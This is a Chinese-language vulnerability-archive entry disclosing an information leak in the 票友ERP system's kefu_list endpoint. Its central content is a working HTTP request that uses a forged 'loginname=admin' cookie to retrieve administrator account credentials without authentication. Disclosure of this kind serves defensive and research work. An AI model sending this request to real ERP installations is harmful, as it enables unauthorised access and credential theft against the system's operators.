---
title: 票友ERP系统kefu_list存在信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄漏
vendor: ''
product: 票友ERP系统
published: '2025-07-30'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9810.html
biupoc_url: https://poc.biu.life/ti/7E7FUUPAjZQ57ZRdWIH0PY4_KhnsIG7hkt-RLr1OZL-SVxbXS5xpUnAkdfferlB-EzpjYjk9-OQ5mgQfCKkzsxp8xuIMkFMHW-Mf
references:
- https://github.com/LJY00008888/-POC/tree/main/%E7%A5%A8%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fkefu_list%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2
- https://www.ddpoc.com/DVB-2025-9810.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://bdziyi.com/58468/
---

# 票友ERP系统kefu_list存在信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7E7FUUPAjZQ57ZRdWIH0PY4_KhnsIG7hkt-RLr1OZL-SVxbXS5xpUnAkdfferlB-EzpjYjk9-OQ5mgQfCKkzsxp8xuIMkFMHW-Mf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄漏
- **影响产品**：票友ERP系统
- **收录日期**：2025-07-30
- **PoC 状态**：Public

## 描述

票友ERP系统存在信息泄露漏洞，未经授权的攻击者可通过该漏洞获取管理员账号密码信息。

## PoC

```http
GET /json_db/kefu_list.aspx?
stype=0&_search=false&nd=1751246532981&rows=25&page=1&sidx=id&sord=asc HTTP/1.1
Host: 
Cookie: pyerpcookie=loginname=admin
```

独立文件：[`pocs/2025/2025_票友erp系统kefu-list存在信息泄露漏洞.http`](../../pocs/2025/2025_票友erp系统kefu-list存在信息泄露漏洞.http)


## 参考链接

- https://github.com/LJY00008888/-POC/tree/main/%E7%A5%A8%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fkefu_list%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2
- https://www.ddpoc.com/DVB-2025-9810.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://bdziyi.com/58468/
